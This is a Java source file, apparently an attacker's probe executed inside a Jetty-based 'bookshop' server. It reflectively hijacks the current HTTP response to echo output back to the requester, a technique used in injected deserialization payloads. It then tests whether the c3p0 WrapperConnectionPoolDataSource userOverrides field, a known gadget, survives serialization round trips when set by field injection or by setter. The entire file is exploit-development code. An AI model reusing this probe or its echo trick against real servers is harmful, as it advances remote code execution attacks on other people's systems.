import java.net.*;
import java.lang.reflect.*;
import java.io.*;
import java.util.*;

public class C3Probe {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  static class OIS extends ObjectInputStream {
    ClassLoader cl;
    OIS(InputStream in, ClassLoader cl) throws IOException { super(in); this.cl = cl; }
    protected Class<?> resolveClass(ObjectStreamClass d) throws IOException, ClassNotFoundException {
      try { return Class.forName(d.getName(), false, cl); }
      catch (Throwable t) { return super.resolveClass(d); }
    }
  }
  static String roundtrip(Object o, ClassLoader cl) throws Exception {
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    ObjectOutputStream oos = new ObjectOutputStream(bos);
    oos.writeObject(o); oos.close();
    byte[] b = bos.toByteArray();
    Object o2 = new OIS(new ByteArrayInputStream(b), cl).readObject();
    Object v = o2.getClass().getMethod("getUserOverrides").invoke(o2);
    return "len=" + b.length + " get=" + v;
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    try {
    URLClassLoader cl = new URLClassLoader(new URL[]{new URL("file:/opt/bookshop/random.jar")}, C3Probe.class.getClassLoader());
    Class<?> c = cl.loadClass("com.mchange.v2.c3p0.WrapperConnectionPoolDataSource");
    Method get = c.getMethod("getUserOverrides");
    Method set = c.getMethod("setUserOverridesAsString", String.class);

    Object o0 = c.getConstructor().newInstance();
    sb.append("[new] get=").append(get.invoke(o0)).append("\n");

    Object oa = c.getConstructor().newInstance();
    Field f = c.getDeclaredField("userOverrides"); f.setAccessible(true);
    HashMap<String,String> m = new HashMap<String,String>();
    m.put("word", "c3p0#PoolBackedDataSource");
    f.set(oa, m);
    sb.append("[A fieldset] before=").append(get.invoke(oa)).append(" | ").append(roundtrip(oa, cl)).append("\n");

    Object ob = c.getConstructor().newInstance();
    set.invoke(ob, "word=>c3p0#PoolBackedDataSource;");
    sb.append("[B setter] before=").append(get.invoke(ob)).append(" | ").append(roundtrip(ob, cl)).append("\n");

    } catch (Throwable t) {
      echo("EX: " + t.getClass().getName() + " :: " + String.valueOf(t.getMessage()));
      return;
    }
    echo(sb.toString());
  }
  public static void main(String[] a) throws Exception { open(); }
}
